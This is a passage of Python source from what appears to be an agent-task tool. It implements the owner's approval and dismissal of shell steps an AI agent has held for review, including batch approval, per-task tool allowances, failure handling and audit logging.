    if (told := _batch.get()) is not None: told.append(f"`{cmd[:300]}` said: {said[-200:] or 'done'}")
    else: _tell(store, tid, f"The owner approved it and Taskuary ran `{cmd[:300]}` in {cwd or 'its folder'}. It said: {said[-300:] or 'done'}.", wake=True)
    store.audit('task', tid, 'shell_act_done', 'owner', 'human', {'what': p.get('what'), 'about': p.get('about'), 'command': cmd[:300], 'said': said[-300:]})
    return {'performed': p.get('what') or cmd[:200], 'said': said[-300:]}


FAILED, NOT_RUN = 'it failed - the agent was told and goes on from there', 'not run - a step before it failed'
# ONE APPROVE FOR A TURN'S HELD STEPS (approve_steps): each step is approved through the one decide door, in order; the agent hears once, at the end
_batch = contextvars.ContextVar('shellgate_batch', default=None)

def approve_steps(store, rids: list, decide, actor: str = 'owner', verb: str = 'approve', allow: bool = False) -> dict:
    """The owner's one Approve on a held-steps card: each review, in the order given, through `decide` (verdicts.decide - the same checks a
    single Approve gets: pending, re-validated, run by perform). Stops at the first that does not go and says which; the rest stay waiting.
    `verb` 'reject': the card's one Dismiss - every step dismissed, the agent told once. `allow`: his "Allow <tool> to this server for this
    task" - the card's one tool and server (its `aim`) run unpressed on this task from now on (presspolicy.allow), and this run is approved."""
    from .timewords import plural
    rvs = [store.get_review(int(r)) for r in rids]
    if not rvs or any(not r or r.get('Kind') != 'action' or json.loads(r.get('DraftText') or '{}').get('action') != 'shell_act' for r in rvs):
        raise ValueError('only held shell steps are approved together')
    if len({r.get('TaskId') for r in rvs}) != 1: raise ValueError('held steps of one task only')
    tid, told, done, failed, refused, busy = rvs[0]['TaskId'], [], [], None, '', ''
    if allow:
        ms = [json.loads(r.get('DraftText') or '{}').get('aim') for r in rvs]
        if verb != 'approve' or not all(ms) or len({json.dumps(m, sort_keys=True) for m in ms}) != 1 or any(r.get('Status') != 'pending' for r in rvs):
            return {'ok': False, 'send_error': 'only a waiting card whose steps reach one server it names can be allowed - nothing was run', 'done': [], 'failed': None, 'left': []}
        pp.allow(store, tid, ms[0], actor)
    tok = _batch.set(told)
    try:
        for i, rv in enumerate(rvs):
            out = decide(store, rv, verb, actor=actor)
            # ...A STEP REFUSED BEFORE IT RAN DID NOT FAIL (the held-steps round, 2026-11-18): a second press of an answered card - a double
            # click, a page or phone that had not read the first - woke the agent with "step 1 failed: this one was already approved". Only a
            # step that ran and failed (its act's own error) is a failure; a refusal stops the card, leaves every step as it stands, tells nobody
            # ...and one its agent's turn is working beside (mid_turn, said by the decide door) waits, lit, for the press it asks for
            if not out.get('ok') and not out.get('act_failed'): refused, busy = out.get('send_error') or 'it was answered already', out.get('busy') or ''; break
            if not out.get('ok'): failed = {'review': rv['ReviewId'], 'step': i + 1, 'error': out.get('send_error') or 'it did not run'}; break
            done.append({'review': rv['ReviewId'], 'result': out.get('result')})
    finally: _batch.reset(tok)
    left = [r['ReviewId'] for r in rvs[len(done) + (1 if failed else 0):]]
    if refused and not done: return {'ok': False, **({'busy': busy} if busy else {'already': True}), 'send_error': refused, 'done': [], 'failed': None, 'left': left}
    ran = '; '.join(told) or 'nothing ran'
    if verb != 'approve':
        if told: _no(store, tid, f"The owner dismissed {plural(len(told), 'held step')}: {ran} - NOT done. {OWNER_NO}")     # ...a call that waited heard it
    elif failed:
        # ...A STEP THAT FAILED IS OVER, AND THE AGENT'S (the owner, 2026-11-10: "no idea what this is. it's broken"): the card read "1 of 2 ran -
        # the rest wait" with Approve still lit under the failure, and the agent - told they still waited - worked the failure while the owner's
        # next press ran the same step into it again. The card is now its record: the failed step and those after it settled, never pressable;
        # the agent is started on what failed, and what it holds next is a new card in its new turn
        for r in [failed['review'], *left]: store.decide_review(r, 'superseded', None, 'taskuary', FAILED if r == failed['review'] else NOT_RUN)
        _tell(store, tid, f"The owner approved {len(rvs)} held steps together. Taskuary ran {len(done)} of them ({ran}); step {failed['step']} "
                          f"failed: {failed['error'][:300]}" + (f"\n\nWhat it printed:\n{raw}\n\n" if (raw := _printed(store, tid)) else '. ') + "Nothing on that card waits on the owner now - the steps after it were not run; "
                          "a step run again is held as a new card for their press.",
              wake=True)
    elif told: _tell(store, tid, f"The owner approved {plural(len(told), 'held step')} together and Taskuary ran them in order: {ran}.", wake=True)
    return {'ok': not (failed or refused), 'done': done, 'failed': failed, 'left': left, **({'send_error': refused} if refused else {})}


def _printed(store, tid: int) -> str:
    "What the last held step that failed on this task printed, whole - the agent's to read; the owner's card says it in one line (failed)."
    r = store._one("SELECT Detail FROM audit WHERE EntityType='task' AND EntityId IN (?,?) AND Action='shell_act_failed' ORDER BY Id DESC LIMIT 1", (int(tid), str(tid)))
    try: return str(json.loads((r or {}).get('Detail') or '{}').get('said') or '').strip()[-1500:]
    except (TypeError, ValueError): return ''


def declined(store, tid: int, p: dict) -> None:
    from . import gate, presswait
    gate.remember(store, tid, p.get('keys'), 'dismissed')
    # ...his no answers the call that waits for it, as his - and nothing else is said
    if presswait.release(p.get('wait'), presswait.DISMISSED, not_approved(f"{p.get('what') or 'the step'} (`{str(p.get('command') or '')[:200]}`)")): return
    if (told := _batch.get()) is not None: return told.append(f"{p.get('what') or 'the step'} (`{str(p.get('command') or '')[:200]}`)")
    _no(store, tid, not_approved(f"{p.get('what') or 'the step'} (`{str(p.get('command') or '')[:200]}`)"))
